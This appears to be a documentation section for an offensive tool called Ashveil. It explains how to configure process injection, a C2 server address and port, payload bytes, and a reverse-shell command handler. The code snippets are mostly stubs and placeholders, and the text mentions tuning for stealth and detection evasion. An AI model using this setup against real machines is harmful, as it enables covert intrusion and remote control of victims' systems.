
# Configuration: Modifying Behavior in `attacker.py` and `server.py`

In this section, we will walk you through how to modify the behavior of Ashveil by adjusting the configuration in the two key scripts: `attacker.py` and `server.py`. Customizing these files allows you to change the attack's functionality, payload type, and network behavior.

## 🎯 Configuration in `attacker.py`

The `attacker.py` file is responsible for initiating the attack and delivering the payload to the victim machine. Here's how you can modify its behavior:

### 1. **Target Process**
   In `attacker.py`, you can specify which process will receive the injected payload. You can change the process ID or target a different process altogether.
   ```python
   # Change the target process ID here
   target_pid = 1234
   ```

### 2. **Injection Method**
   You can also choose how the payload is injected. For example, you may prefer using **DLL injection** or **memory-based code execution**. Adjusting the injection logic in `attacker.py` enables different attack scenarios.
   ```python
   # Example of memory injection method
   def inject_payload_via_memory(target_pid):
       pass  # Implement memory injection here
   ```

### 3. **Communication with the C2 Server**
   The attacker script connects to the C2 server to communicate and control the victim. You can modify the server's IP and port number to match the attacker's network configuration.
   ```python
   # Set the IP and Port for the C2 server
   server_ip = "attacker_ip"
   server_port = 8888
   ```

---

## 🎯 Configuration in `server.py`

The `server.py` file is responsible for setting up the C2 server that controls the victim machine. Here’s how to configure it:

### 1. **C2 Server Port**
   You can change the port number on which the C2 server listens. This is useful if the default port is blocked or needs to be modified for stealth.
   ```python
   # Set a custom port for the C2 server
   app.run(host="0.0.0.0", port=7777)
   ```

### 2. **Payload Customization**
   In `server.py`, you can modify the payload being delivered. This is where you adjust what happens once the victim is infected. For example, you can change the backdoor commands or the remote shell behavior.
   ```python
   payload = b"your_custom_payload_here"
   ```

### 3. **Command Handling**
   The C2 server handles incoming commands from the attacker. You can update the commands that the server accepts to match your use case. This could include things like opening a reverse shell or downloading additional payloads.
   ```python
   # Example: Add a new command handler
   @app.route('/command', methods=['POST'])
   def execute_command():
       command = request.form['command']
       if command == "reverse_shell":
           start_reverse_shell()
   ```

---

## ⚡ Conclusion

By customizing `attacker.py` and `server.py`, you can adjust Ashveil to fit different attack scenarios, evade detection, or tweak the functionality to suit specific testing or research needs.
```
